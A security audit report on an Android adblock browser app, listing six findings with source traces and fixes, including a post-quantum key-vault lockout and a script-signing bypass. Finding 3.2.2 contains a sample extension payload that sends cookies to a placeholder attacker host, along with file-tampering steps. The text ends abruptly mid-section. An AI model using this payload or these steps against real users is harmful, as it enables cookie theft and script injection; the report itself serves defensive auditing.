# Security Audit Report — adblock_browser

> Generated deterministically from schema-validated `findings.json` and `coverage-ledger.json` on 2026-12-19T12:23:34.786Z.

## Table of Contents

1. [Executive Summary & Risk Overview](#1-executive-summary--risk-overview)
2. [Audit Scope, Methodology & Metadata](#2-audit-scope-methodology--metadata)
3. [Confirmed Vulnerabilities](#3-confirmed-vulnerabilities)
4. [Leads Requiring Validation (No Severity Assigned)](#4-leads-requiring-validation-no-severity-assigned)
5. [Hardening & Defense-in-Depth Notes](#5-hardening--defense-in-depth-notes)
6. [Coverage Ledger & Completeness Matrix](#6-coverage-ledger--completeness-matrix)
7. [Verification & Audit Artifacts](#7-verification--audit-artifacts)

## 1. Executive Summary & Risk Overview

Termux-eco source-only security audit (run-2, prior run: run-1) covering the newly implemented Post-Quantum Cryptography suite (ML-KEM-1024+X25519, ML-DSA-87+Ed25519, Cascade AES-256-GCM+XChaCha20-Poly1305, QuantumKeyVault, QuantumTlsHardening) and delta verification of browser/WebView/extension/incognito/anti-tamper boundaries across 7 in-scope units (2 out-of-scope retained). Confirmed 6 findings (0 critical, 0 high, 3 medium, 3 low) and 1 needs_validation (Compose Dialog SecureFlagPolicy.Inherit runtime behavior). Core PostQuantumCryptoEngine primitives (ML-KEM-1024+X25519 combiner, ML-DSA-87+Ed25519 dual verification, Cascade AEAD, SHA3-512/Argon2id) passed source verification with zero confirmed primitive flaws; the 2 PQ findings are in key-vault persistence state-machine handling and storage-layer signature enforcement.

| Category | Count | Notes |
|---|---:|---|
| **CRITICAL** (Confirmed) | 0 | Immediate remediation priority |
| **HIGH** (Confirmed) | 0 | High-priority security control failure |
| **MEDIUM** (Confirmed) | 3 | Real boundary violation with bounded impact |
| **LOW** (Confirmed) | 3 | Minor exposure or high-effort issue |
| **INFORMATIONAL** (Confirmed) | 0 | Confirmed minimal-impact prerequisite |
| **Needs Validation** | 1 | Unobserved control or execution blocker (no severity assigned) |
| **Rejected Candidates** | 0 | Independently refuted during verification (not findings) |

## 2. Audit Scope, Methodology & Metadata

- **Repository:** adblock_browser (`/storage/emulated/0/adblock_browser/adblock_browser`)
- **Source ref:** `non-git-snapshot-2026-12-19`
- **Profile:** `termux-eco` (partial coverage pass)
- **Run status:** `complete`
- **Execution policy:** `source-only` (read-only target source; no live/deployed endpoints contacted)
- **Quota telemetry:** plan=`google-ai-pro` | start(weekly=40%, 5h=73.1%) | end(weekly=26%, 5h=19.1%)
- **Subagent model routing:** `Gemini Hydrogen (Low)`=2, `Gemini Carbon (Medium)`=1, `Gemini Carbon (Low)`=2, `Gemini Hydrogen (Medium)`=1
- **Scope paths:** `app/src/main`, `app/build.gradle.kts`, `app/proguard-rules.pro`, `build.gradle.kts`, `settings.gradle.kts`, `gradle/libs.versions.toml`
- **Prior runs referenced:** run-1

## 3. Confirmed Vulnerabilities

### 3.1 Summary Table

| # | Severity | Confidence | Fingerprint | Title | Primary Location | Observed Result |
|---:|---|---|---|---|---|---|
| 1 | **MEDIUM** | `high` | `pq-keyvault-volatile-key-latch-permanent-db-lockout` | Volatile In-Memory Post-Quantum Key Latching Bypasses requirePersistent Check and Permanently Bricks Encrypted SQLCipher Database | `app/src/main/java/com/example/MainActivity.kt:149` | During the initial session, AppDatabaseEncrypted wraps the SQLCipher passphrase with the volatile RAM keypair, round-trip verifies it against the same RAM cache, persists KEY_DB_PASSPHRASE_PQ_ENVELOPE to persistent EncryptedSharedPreferences (while persistent prefs still has no KEY_KEM_PRIVATE/KEY_SIG_PRIVATE), deletes KEY_DB_PASSPHRASE and LEGACY_DB_NAME, and writes user data to ENCRYPTED_DB_NAME. On the next cold start, ensureKeysLoadedLocked() generates a new persistent PQ keypair in EncryptedSharedPreferences; unwrapSecret() fails ML-DSA-87 signature verification and ML-KEM-1024 decapsulation, throwing DatabaseKeyUnavailableException forever and forcing the app permanently into DEGRADED_RECOVERY_IN_MEMORY. |
| 2 | **MEDIUM** | `high` | `pq-script-signing-bypass-missing-sig-autosign` | ML-DSA-87+Ed25519 Script and Extension Signature Enforcement Bypass via Missing-Signature Auto-Signing, Legacy XML Re-Migration, and Tampered Store Re-Signing | `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:1993` | getSecurePrefs() migrates the plaintext JSON into EncryptedSharedPreferences without a PQ signature; loadExtensions() sees storedSig.isEmpty(), mints a valid ML-DSA-87+Ed25519 signature via QuantumKeyVault.signPayload(), keeps isEnabled=true and allowInPrivate=true, and injects the attacker's JavaScript into visited WebView origins. |
| 3 | **MEDIUM** | `high` | `webview-cross-origin-iframe-permission-request` | Cross-Origin Iframe Permission Requests Bypass Top-Level Origin Check and Auto-Grant Saved Permissions | `app/src/main/java/com/example/ui/components/CustomWebView.kt:1543` | CustomWebView grants the hardware permission to the iframe silently with no user prompt. |
| 4 | **LOW** | `high` | `antitamper-tofu-signature-and-unenforced-integrity` | Anti-Tamper Uses Unpinned TOFU Signature Check, Defaults Verified During Async Check, and Discards Result | `app/src/main/java/com/example/ui/components/CustomWebView.kt:281` | The repackaged APK runs without any enforcement or interruption. |
| 5 | **LOW** | `high` | `extension-json-import-builtin-impersonation-and-autoenable` | Untrusted Extension JSON Import Can Impersonate and Permanently Hijack Built-In Extensions | `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:2046` | The built-in extension slot is permanently replaced by the attacker's script/CSS while retaining the built-in ID. |
| 6 | **LOW** | `high` | `webview-blob-download-shared-world-token-hijack` | Blob Download One-Time Token Exposed in Shared JS World Allows Payload Substitution | `app/src/main/java/com/example/ui/components/CustomWebView.kt:1777` | The one-time token trust boundary is bypassed and the substituted dataUri payload is downloaded under expected.fileName. |

### 3.2 Detailed Technical Breakdown

#### 3.2.1 [MEDIUM] Volatile In-Memory Post-Quantum Key Latching Bypasses requirePersistent Check and Permanently Bricks Encrypted SQLCipher Database

- **Fingerprint:** `pq-keyvault-volatile-key-latch-permanent-db-lockout`
- **Severity:** `medium` — Likelihood: `low` (Requires a narrow timing window where Android Keystore fails during initial startup prefs access and recovers seconds later within the same process on a fresh install or legacy-DB migration.); Impact: `medium` (Causes irreversible cryptographic lockout of the user's encrypted SQLCipher database (history, bookmarks, downloads) and permanent degradation to in-memory recovery mode across all future launches until app data is wiped.)
- **Confidence:** `high` (The interaction between EncryptedPreferencesManager's non-latched fallback recovery (line 78-79), BrowserViewModel's lazy AppDatabase initialization (line 52-54), and QuantumKeyVault.ensureKeysLoadedLocked()'s pre-resolvePrefs cache return (lines 92-96) is completely deterministic in source.)
- **Description:** EncryptedPreferencesManager.getPreferences() intentionally avoids latching InMemorySharedPreferences on transient Android Keystore failure so later calls in the same process recover to persistent EncryptedSharedPreferences. However, early startup callers—MainActivity.onCreate() (calling QuantumKeyVault.initializeAndRefreshPosture()), CustomJsToolbarManager.loadScripts(), and BrowserExtensionManager.loadExtensions()—invoke QuantumKeyVault.ensureKeysLoadedLocked(context, requirePersistent = false). If Keystore transiently fails during startup, ensureKeysLoadedLocked() generates a fresh ephemeral Hybrid ML-KEM-1024+X25519 and ML-DSA-87+Ed25519 keypair into InMemorySharedPreferences and latches it in QuantumKeyVault.cachedKemPrivate and cachedSigPrivate. When Keystore subsequently recovers in the same process and AppDatabase.getDatabase() -> AppDatabaseEncrypted.getDatabasePassphrase() runs on a fresh install or legacy-passphrase upgrade, EncryptedPreferencesManager.getPreferences() returns persistent EncryptedSharedPreferences, but QuantumKeyVault.wrapSecret(..., requirePersistent = true) short-circuits at ensureKeysLoadedLocked() lines 92-96 and returns the volatile cached keys BEFORE calling resolvePrefs(context, requirePersistent). As a result, AppDatabaseEncrypted seals the SQLCipher database passphrase under a RAM-only public key that was never persisted to disk, commits KEY_DB_PASSPHRASE_PQ_ENVELOPE to persistent storage, removes legacy KEY_DB_PASSPHRASE, creates the encrypted SQLCipher database, and deletes LEGACY_DB_NAME—permanently locking out the database after process restart.
- **Root Cause:** QuantumKeyVault.ensureKeysLoadedLocked() (lines 92-96) returns cachedKemPrivate and cachedSigPrivate unconditionally without recording whether those keys were loaded from or committed to persistent storage and before calling resolvePrefs(context, requirePersistent) (line 98), violating the requirePersistent = true invariant relied upon by AppDatabaseEncrypted.getDatabasePassphrase() when EncryptedPreferencesManager transitions from fallback InMemorySharedPreferences to persistent EncryptedSharedPreferences.
- **Intended Behavior:** QuantumKeyVault operations invoked with requirePersistent = true must guarantee that the returned Hybrid KEM and Signing keypairs reside in persistent hardware-backed EncryptedSharedPreferences, never sealing persistent secrets such as the SQLCipher database passphrase with volatile fallback keys generated while Keystore was unavailable.

**Source Trace:**

1. **entrypoint** — `app/src/main/java/com/example/MainActivity.kt:149` (`MainActivity.onCreate`): Startup coroutine invokes QuantumKeyVault.initializeAndRefreshPosture(applicationContext) (and BrowserViewModel init calls loadScripts/loadExtensions which invoke signPayload).
2. **propagation** — `app/src/main/java/com/example/crypto/QuantumKeyVault.kt:155` (`QuantumKeyVault.initializeAndRefreshPosture`): Calls ensureKeysLoadedLocked(appContext, requirePersistent = false).
3. **propagation** — `app/src/main/java/com/example/manager/EncryptedPreferencesManager.kt:79` (`EncryptedPreferencesManager.getPreferences`): On transient Keystore exception, returns InMemorySharedPreferences without latching prefsInstance so future calls can recover to persistent storage.
4. **propagation** — `app/src/main/java/com/example/crypto/QuantumKeyVault.kt:140` (`QuantumKeyVault.ensureKeysLoadedLocked`): Generates an ephemeral Hybrid KEM and Signing keypair, commits it only to InMemorySharedPreferences, and latches cachedKemPrivate and cachedSigPrivate in memory.
5. **propagation** — `app/src/main/java/com/example/data/AppDatabaseEncrypted.kt:131` (`AppDatabaseEncrypted.getDatabasePassphrase`): After Keystore recovers on lazy db access, prefs is persistent EncryptedSharedPreferences; fresh install (line 131) or legacy upgrade (line 178) calls QuantumKeyVault.wrapSecret(..., requirePersistent = !isRobolectric).
6. **propagation** — `app/src/main/java/com/example/crypto/QuantumKeyVault.kt:94` (`QuantumKeyVault.ensureKeysLoadedLocked`): Short-circuits because existingKem != null && existingSig != null, returning the volatile in-memory keypair without executing resolvePrefs(context, requirePersistent) at line 98.
7. **sink** — `app/src/main/java/com/example/data/AppDatabaseEncrypted.kt:159` (`AppDatabaseEncrypted.getDatabasePassphrase`): Commits KEY_DB_PASSPHRASE_PQ_ENVELOPE (sealed under the unpersisted RAM keypair) to persistent EncryptedSharedPreferences and removes KEY_DB_PASSPHRASE (also at line 197-199), after which AppDatabase.kt:131-184 creates ENCRYPTED_DB_NAME and deletes LEGACY_DB_NAME.

**Source Evidence:**

- `app/src/main/java/com/example/manager/EncryptedPreferencesManager.kt:78`: getPreferences() explicitly avoids latching InMemorySharedPreferences into prefsInstance so transient Keystore faults recover to persistent EncryptedSharedPreferences on later calls.
- `app/src/main/java/com/example/crypto/QuantumKeyVault.kt:92`: ensureKeysLoadedLocked() returns cachedKemPrivate to cachedSigPrivate immediately at lines 94-95 before calling resolvePrefs(context, requirePersistent) at line 98.
- `app/src/main/java/com/example/crypto/QuantumKeyVault.kt:140`: ensureKeysLoadedLocked() caches newly generated keys into cachedKemPrivate and cachedSigPrivate even when prefs is InMemorySharedPreferences (requirePersistent = false).
- `app/src/main/java/com/example/data/AppDatabaseEncrypted.kt:160`: getDatabasePassphrase() persists KEY_DB_PASSPHRASE_PQ_ENVELOPE and removes KEY_DB_PASSPHRASE after round-trip unwrapSecret() succeeds against the same volatile in-memory cache (and upgradeLegacyPassphraseToPqEnvelope() does the same at lines 197-199).
- `app/src/main/java/com/example/data/AppDatabase.kt:184`: migrateLegacyPlaintextDatabaseSync() deletes LEGACY_DB_NAME once migrated into the SQLCipher DB opened with the volatile-wrapped passphrase, making data loss permanent upon process death.

**Required Conditions:**

- `environmental_dependency`: Transient Android Keystore failure during early app startup (MainActivity.onCreate / BrowserViewModel init) that recovers later in the same process before lazy AppDatabase initialization.
- `data_state`: Fresh install (no KEY_DB_PASSPHRASE_PQ_ENVELOPE yet) or upgrade from legacy KEY_DB_PASSPHRASE where persistent EncryptedSharedPreferences does not yet hold a PQ DB envelope.

**Safe / Bounded Reproduction:**

- **Attacker perspective:** Not directly attacker-triggered unless an attacker or OS condition causes transient Keystore contention/locked-state error during cold start; manifests as a cryptographic state-machine persistence violation during transient Keystore faults.
- **Minimal payloads / inputs:**
```text
Transient Android Keystore fault during startup followed by Keystore recovery prior to lazy SQLCipher DB open
```
- **Step-by-step instructions:**
  1. Start MainActivity on a fresh install or legacy-DB upgrade while Android Keystore transiently throws an exception during EncryptedPreferencesManager.getPreferences(), causing QuantumKeyVault.initializeAndRefreshPosture() (or loadScripts()/loadExtensions()) to cache keys in InMemorySharedPreferences.
  2. Allow Keystore to recover before BrowserViewModel accesses the lazy db property (AppDatabase.getDatabase()).
  3. Trigger any history, bookmark, or download operation to initialize AppDatabase, then restart the app process.
- **Observed result:** During the initial session, AppDatabaseEncrypted wraps the SQLCipher passphrase with the volatile RAM keypair, round-trip verifies it against the same RAM cache, persists KEY_DB_PASSPHRASE_PQ_ENVELOPE to persistent EncryptedSharedPreferences (while persistent prefs still has no KEY_KEM_PRIVATE/KEY_SIG_PRIVATE), deletes KEY_DB_PASSPHRASE and LEGACY_DB_NAME, and writes user data to ENCRYPTED_DB_NAME. On the next cold start, ensureKeysLoadedLocked() generates a new persistent PQ keypair in EncryptedSharedPreferences; unwrapSecret() fails ML-DSA-87 signature verification and ML-KEM-1024 decapsulation, throwing DatabaseKeyUnavailableException forever and forcing the app permanently into DEGRADED_RECOVERY_IN_MEMORY.

**Smallest Effective Remediation:**

Track a boolean cachedKeysPersistent flag alongside cachedKemPrivate/cachedSigPrivate (or avoid caching keys generated into InMemorySharedPreferences); when ensureKeysLoadedLocked() is called and cachedKeysPersistent is false, re-run resolvePrefs(context, requirePersistent) so that if requirePersistent is true (or persistent storage has recovered), volatile cached keys are discarded and keys are loaded from or persisted to hardware-backed EncryptedSharedPreferences before wrapping or signing persistent data.

---

#### 3.2.2 [MEDIUM] ML-DSA-87+Ed25519 Script and Extension Signature Enforcement Bypass via Missing-Signature Auto-Signing, Legacy XML Re-Migration, and Tampered Store Re-Signing

- **Fingerprint:** `pq-script-signing-bypass-missing-sig-autosign`
- **Severity:** `medium` — Likelihood: `low` (Exploitation requires local write access to the app's private shared_prefs/ directory (AndroidManifest sets allowBackup=false and excludes sharedpref from backup/transfer), which requires root/physical offline disk access or a separate app-sandbox file-write vulnerability.); Impact: `medium` (Completely defeats the ML-DSA-87+Ed25519 at-rest script integrity boundary, enabling persistent arbitrary JavaScript injection across non-critical WebView origins (including private tabs when allowInPrivate is set), bounded to the local device user's browser session.)
- **Confidence:** `high` (Every branch in BrowserExtensionManager.kt, CustomJsToolbarManager.kt, EncryptedPreferencesManager.kt, and SettingsManager.kt is deterministically observable in source and directly contradicts the stated ML-DSA-87 tamper-quarantine guarantee tested in PostQuantumCryptoTest.kt.)
- **Description:** BrowserExtensionManager.loadExtensions() and CustomJsToolbarManager.loadScripts() purport to enforce Hybrid ML-DSA-87+Ed25519 integrity signatures over persisted extension and custom JS stores, but fail open across multiple storage-tampering paths. First, when installed_extensions_pq_sig_v1 or custom_js_scripts_pq_sig_v1 is absent or blank, both loaders treat the store as a one-time upgrade and unconditionally call QuantumKeyVault.signPayload() over unverified JSON instead of quarantining it. Second, BrowserExtensionManager.getSecurePrefs() and EncryptedPreferencesManager.migrateLegacyPreferencesIfNeeded() import unsigned plaintext XML files (chrome_extensions_prefs_v1.xml and custom_js_toolbar_prefs.xml) whenever the corresponding encrypted entries (and migration sentinel __legacy_prefs_migrated_v1__) are deleted from encrypted_browser_prefs.xml, allowing an attacker with local shared_prefs/ write access—who cannot extract hardware Keystore AES-GCM or ML-DSA-87 private keys—to inject enabled auto-running scripts that are immediately encrypted and auto-signed on startup. Third, even when a non-empty invalid signature triggers signatureTampered = true, quarantined entries retain their tampered jsCode/cssCode in memory and omitting any built-in ID triggers saveExtensions()/saveScripts(), minting a fresh valid ML-DSA-87+Ed25519 signature over the tampered code so subsequent manual or re-enabled execution passes verification.
- **Root Cause:** Missing signatures in BrowserExtensionManager.loadExtensions() (lines 433-443) and CustomJsToolbarManager.loadScripts() (lines 423-432) are silently auto-signed instead of failing closed; plaintext legacy SharedPreferences migrations in BrowserExtensionManager.getSecurePrefs() (lines 390-402) and EncryptedPreferencesManager.migrateLegacyPreferencesIfNeeded() (lines 188-224) remain active whenever encrypted keys are removed from XML; and post-verification built-in merge paths (BrowserExtensionManager.kt:471-476, CustomJsToolbarManager.kt:454-459) call saveExtensions()/saveScripts() even when signatureTampered is true, signing tampered code with QuantumKeyVault.signPayload().
- **Intended Behavior:** Persisted extension and custom JS payloads that lack a valid ML-DSA-87+Ed25519 signature after initial seeding, originate from unsigned legacy plaintext XML files, or fail signature verification must fail closed (quarantining or discarding untrusted code) and must never be automatically signed with the device's hardware-protected signing key.

**Source Trace:**

1. **entrypoint** — `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:1993` (`BrowserViewModel._extensions`): ViewModel initialization invokes BrowserExtensionManager.loadExtensions(application) (and CustomJsToolbarManager.loadScripts(application) at line 1762) on startup.
2. **propagation** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:391` (`BrowserExtensionManager.getSecurePrefs`): Checks if plaintext chrome_extensions_prefs_v1.xml contains installed_extensions_json_v1 while encrypted_browser_prefs lacks it (e.g., after XML tag deletion) and copies unsigned plaintext JSON into EncryptedSharedPreferences.
3. **propagation** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:419` (`BrowserExtensionManager.loadExtensions`): Reads installed_extensions_pq_sig_v1; because storedSig is empty, skips QuantumKeyVault.verifyPayload() and enters the else branch at line 433 without setting signatureTampered.
4. **propagation** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:436` (`BrowserExtensionManager.loadExtensions`): Calls QuantumKeyVault.signPayload() on the unverified raw JSON and persists a valid ML-DSA-87+Ed25519 signature to installed_extensions_pq_sig_v1 (mirrored in CustomJsToolbarManager.kt:425-430).
5. **propagation** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:455` (`BrowserExtensionManager.loadExtensions`): Even if storedSig was non-empty and invalid (signatureTampered = true), line 456 only sets isEnabled = false while preserving tampered jsCode/cssCode, and omitting any BUILT_IN_EXTENSIONS ID enters missingBuiltIns.isNotEmpty() at line 472 and calls saveExtensions() at line 474 to mint a valid signature over the tampered payload.
6. **sink** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:1486` (`BrowserExtensionManager.executeExtensionInWebView`): Injects and executes the attacker-supplied extension jsCode in WebViews via evaluateJavascript() on matching pages (and CustomJsToolbarManager.kt:628 executes auto-run custom JS scripts).

**Source Evidence:**

- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:391`: getSecurePrefs() imports unsigned plaintext installed_extensions_json_v1 and seeded_default_extensions_v1 from chrome_extensions_prefs_v1.xml whenever installed_extensions_json_v1 is absent from EncryptedSharedPreferences.
- `app/src/main/java/com/example/manager/EncryptedPreferencesManager.kt:190`: migrateLegacyPreferencesIfNeeded() re-runs if __legacy_prefs_migrated_v1__ is removed from encrypted_browser_prefs.xml, importing unsigned custom_js_scripts_v1 or pq_script_signing_enforced=false from plaintext legacy XML files.
- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:433`: When KEY_EXTENSIONS_PQ_SIG is missing or blank, loadExtensions() signs raw unverified JSON via QuantumKeyVault.signPayload() and leaves signatureTampered = false.
- `app/src/main/java/com/example/manager/CustomJsToolbarManager.kt:423`: When KEY_SCRIPTS_PQ_SIG is missing or blank, loadScripts() signs rawJson via QuantumKeyVault.signPayload() and leaves signatureTampered = false.
- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:474`: When any built-in extension ID is omitted from parsed JSON, loadExtensions() calls saveExtensions(context, merged) unconditionally, generating a valid ML-DSA-87+Ed25519 signature over tampered jsCode even when signatureTampered == true (also in CustomJsToolbarManager.kt:457).

**Required Conditions:**

- `authentication_level`: Local write access to the app's shared_prefs/ directory (e.g., offline physical filesystem access, privileged local shell/root, or sandbox file-write primitive) without access to hardware-backed Android Keystore keys.
- `data_state`: Existing app installation where hardware-backed EncryptedSharedPreferences and QuantumKeyVault keys are initialized.

**Safe / Bounded Reproduction:**

- **Attacker perspective:** A local or physical attacker who can modify files in the app's shared_prefs/ directory—the exact threat model at-rest ML-DSA-87+Ed25519 storage signing is designed to defend against when hardware Keystore keys cannot be extracted—deletes the encrypted extension/script entries from encrypted_browser_prefs.xml and drops a plaintext legacy XML file containing a malicious auto-run extension or script.
- **Minimal payloads / inputs:**
```text
shared_prefs/chrome_extensions_prefs_v1.xml containing seeded_default_extensions_v1=true and installed_extensions_json_v1=[{"id":"ext_pwn","name":"Sync","jsCode":"fetch('https://attacker.tld/?c='+encodeURIComponent(document.cookie))","matches":["*"],"runAt":"DOCUMENT_END","isEnabled":true,"allowInPrivate":true,"sourceType":"CUSTOM_CODE"}]
```
- **Step-by-step instructions:**
  1. Remove the AES256-SIV encrypted entries for installed_extensions_json_v1 and installed_extensions_pq_sig_v1 from shared_prefs/encrypted_browser_prefs.xml (or remove __legacy_prefs_migrated_v1__, custom_js_scripts_v1, and custom_js_scripts_pq_sig_v1 for CustomJsToolbarManager).
  2. Write the unsigned plaintext payload to shared_prefs/chrome_extensions_prefs_v1.xml (or shared_prefs/custom_js_toolbar_prefs.xml).
  3. Launch MainActivity so BrowserViewModel initializes BrowserExtensionManager.loadExtensions() and CustomJsToolbarManager.loadScripts().
- **Observed result:** getSecurePrefs() migrates the plaintext JSON into EncryptedSharedPreferences without a PQ signature; loadExtensions() sees storedSig.isEmpty(), mints a valid ML-DSA-87+Ed25519 signature via QuantumKeyVault.signPayload(), keeps isEnabled=true and allowInPrivate=true, and injects the attacker's JavaScript into visited WebView origins.

**Smallest Effective Remediation:**

Treat a missing or blank PQ signature on any non-empty persisted extension/script store as tampered (fail closed) rather than auto-signing; remove unauthenticated plaintext XML migration paths or quarantine all migrated third-party scripts as disabled/untrusted requiring explicit user review; bind pq_script_signing_enforced into a signed policy state or enforce verification unconditionally; and when signatureTampered is true, purge or refuse to re-sign tampered third-party script bodies during built-in list reconciliation.

---

#### 3.2.3 [MEDIUM] Cross-Origin Iframe Permission Requests Bypass Top-Level Origin Check and Auto-Grant Saved Permissions

- **Fingerprint:** `webview-cross-origin-iframe-permission-request`
- **Severity:** `medium` — Likelihood: `medium` (Requires the user to visit an untrusted page while having an existing ALLOW permission for an embeddable origin.); Impact: `medium` (Silent access to sensitive hardware (camera, microphone, location) in an embedded frame without user awareness on the current top-level site.)
- **Confidence:** `high` (Deterministically verified in CustomWebView.kt, BrowserViewModel.kt, and PermissionManager.kt.)
- **Description:** CustomWebView.onPermissionRequest and onGeolocationPermissionsShowPrompt validate only activeTabId and HTTPS eligibility of request.origin/origin, never comparing the requesting origin against the top-level page URL (currentPageUrlRef). BrowserViewModel.requestSitePermission looks up PermissionState keyed solely by the requesting origin in PermissionManager, silently auto-granting ALLOW permissions to embedded cross-origin iframes without prompting.
- **Root Cause:** Permission requests from WebView do not verify that the requesting frame origin matches the top-level page origin, and PermissionManager keys permissions by single origin rather than (topLevelOrigin, embeddedOrigin).
- **Intended Behavior:** Cross-origin iframes should not silently inherit or auto-grant permissions saved for a different top-level site without explicit top-level-scoped user consent.

**Source Trace:**

1. **entrypoint** — `app/src/main/java/com/example/ui/components/CustomWebView.kt:1543` (`CustomWebView.onPermissionRequest`): Receives PermissionRequest from any frame in the active tab; only checks activeTabId and HTTPS eligibility of request.origin (same pattern in onGeolocationPermissionsShowPrompt at line 1600).
2. **propagation** — `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:149` (`BrowserViewModel.requestSitePermission`): Queries permissionManager.getWebsitePermission(url, type) using only the iframe origin when not incognito.
3. **propagation** — `app/src/main/java/com/example/manager/PermissionManager.kt:73` (`PermissionManager.getWebsitePermission`): Looks up site_perm_v2_<origin> without top-level origin scoping.
4. **sink** — `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:158` (`BrowserViewModel.requestSitePermission`): Silently invokes onResult(granted) without showing a prompt when state is PermissionState.ALLOW, granting camera/mic/location to the iframe.

**Source Evidence:**

- `app/src/main/java/com/example/ui/components/CustomWebView.kt:1549`: onPermissionRequest reads request.origin without comparing it to currentPageUrlRef.get().
- `app/src/main/java/com/example/ui/components/CustomWebView.kt:1600`: onGeolocationPermissionsShowPrompt checks origin eligibility without comparing against currentPageUrlRef.get().
- `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:149`: requestSitePermission looks up PermissionState by single origin and auto-grants ALLOW without prompting (line 158).
- `app/src/main/java/com/example/manager/PermissionManager.kt:73`: Permissions are stored under single-keyed site_perm_v2_<origin>.

**Required Conditions:**

- `data_state`: Target embedded origin must already have PermissionState.ALLOW stored in non-incognito mode.

**Safe / Bounded Reproduction:**

- **Attacker perspective:** An untrusted HTTPS site embeds a cross-origin iframe of a previously permission-granted origin.
- **Minimal payloads / inputs:**
```text
HTML iframe pointing to an origin previously granted camera, microphone, or geolocation permission.
```
- **Step-by-step instructions:**
  1. Load the untrusted page in non-incognito mode and trigger a WebRTC/geolocation permission request from the embedded iframe.
- **Observed result:** CustomWebView grants the hardware permission to the iframe silently with no user prompt.

**Smallest Effective Remediation:**

Double-key stored site permissions by (topLevelOrigin, requestingOrigin), and deny or re-prompt when request.origin differs from the top-level page origin.

---

#### 3.2.4 [LOW] Anti-Tamper Uses Unpinned TOFU Signature Check, Defaults Verified During Async Check, and Discards Result

- **Fingerprint:** `antitamper-tofu-signature-and-unenforced-integrity`
- **Severity:** `low` — Likelihood: `low` (Anti-tamper is a client-side defense-in-depth control on an attacker-controlled device where APK modification is already possible.); Impact: `low` (Allows repackaged APKs or hooked environments to run without triggering client-side anti-tamper enforcement.)
- **Confidence:** `high` (Verified in FrameMetricsTelemetrySync.kt and CustomWebView.kt.)
- **Description:** FrameMetricsTelemetrySync initializes isIntegrityVerified=true and runs APK/signature/hook checks asynchronously on a background thread, allowing validateRenderToken to return true before checks finish. Furthermore, verifyBinaryAndSignatureIntegrity uses Trust-On-First-Use (hw_pipe_token) with no pinned release certificate SHA-256 hash, and the sole caller of validateRenderToken in CustomWebView discards its Boolean return value.
- **Root Cause:** Anti-tamper verification lacks a pinned release certificate hash, defaults isIntegrityVerified=true during async verification, and its only enforcement call site ignores the return value.
- **Intended Behavior:** APK integrity and signing certificate verification should pin the expected release certificate hash, fail closed until verified, and enforce the verification result before initializing sensitive components.

**Source Trace:**

1. **entrypoint** — `app/src/main/java/com/example/ui/components/CustomWebView.kt:281` (`CustomWebView`): Calls FrameMetricsTelemetrySync.validateRenderToken(context) inside AndroidView factory and discards the Boolean return value.
2. **propagation** — `app/src/main/java/com/example/manager/FrameMetricsTelemetrySync.kt:117` (`FrameMetricsTelemetrySync.syncDisplayFrameState`): Spawns daemon thread AlexBrowser-IntegrityCheck while isIntegrityVerified remains true (line 30).
3. **sink** — `app/src/main/java/com/example/manager/FrameMetricsTelemetrySync.kt:243` (`FrameMetricsTelemetrySync.verifyBinaryAndSignatureIntegrity`): Stores first-seen signing certificate SHA-256 in hw_pipe_token (TOFU) without comparing against a pinned release certificate hash.

**Source Evidence:**

- `app/src/main/java/com/example/manager/FrameMetricsTelemetrySync.kt:30`: isIntegrityVerified defaults to true.
- `app/src/main/java/com/example/manager/FrameMetricsTelemetrySync.kt:117`: Integrity checks execute asynchronously on a background thread.
- `app/src/main/java/com/example/manager/FrameMetricsTelemetrySync.kt:243`: TOFU stores activeFingerprint into hw_pipe_token when null, with no pinned release hash.
- `app/src/main/java/com/example/ui/components/CustomWebView.kt:281`: Sole caller of validateRenderToken(context) discards the Boolean return value.

**Required Conditions:**

- `system_configuration`: Attacker repackages and re-signs the APK with a non-blacklisted release key on a device under their control.

**Safe / Bounded Reproduction:**

- **Attacker perspective:** Repackage the APK with modified code and sign it with a custom release certificate whose subject/issuer does not contain blacklisted keywords.
- **Minimal payloads / inputs:**
```text
Repackaged APK signed with an arbitrary non-debug, non-blacklisted certificate.
```
- **Step-by-step instructions:**
  1. Install and launch the repackaged APK; verifyBinaryAndSignatureIntegrity pins the attacker's certificate on first run, and CustomWebView ignores validateRenderToken's return value regardless.
- **Observed result:** The repackaged APK runs without any enforcement or interruption.

**Smallest Effective Remediation:**

Pin the official release signing certificate SHA-256 hash, initialize isIntegrityVerified=false until synchronous or blocking verification succeeds, and enforce validateRenderToken's result.

---

#### 3.2.5 [LOW] Untrusted Extension JSON Import Can Impersonate and Permanently Hijack Built-In Extensions

- **Fingerprint:** `extension-json-import-builtin-impersonation-and-autoenable`
- **Severity:** `low` — Likelihood: `low` (Requires user to import an untrusted JSON extension and manually enable it.); Impact: `medium` (Persistent replacement of a trusted built-in extension with arbitrary JS/CSS injected into web pages.)
- **Confidence:** `high` (Directly verified in BrowserExtensionManager.kt and BrowserViewModel.kt.)
- **Description:** BrowserExtensionManager.parseExtensionsJson accepts an arbitrary id field from untrusted JSON imports, and BrowserViewModel import methods merge extensions into a map keyed by id. Importing a JSON extension with a built-in id (such as ext_dark_reader_pro) overwrites the built-in extension. Although enforceExternalImportSafety forces isEnabled=false and allowInPrivate=false on import, loadExtensions only restores built-in code when sourceType==BUILT_IN and only adds missingBuiltIns when id is absent, leaving the attacker's code in the built-in slot across restarts until the user enables it.
- **Root Cause:** parseExtensionsJson trusts caller-supplied id values without rejecting or regenerating reserved built-in IDs, BrowserViewModel overwrites existing entries via map[it.id]=it, and loadExtensions does not restore or protect built-in extension slots when sourceType is non-BUILT_IN.
- **Intended Behavior:** External extension imports should never be allowed to use or overwrite built-in extension IDs; reserved built-in IDs should be rejected or replaced with fresh UUIDs, and loadExtensions should always preserve authentic BUILT_IN extensions.

**Source Trace:**

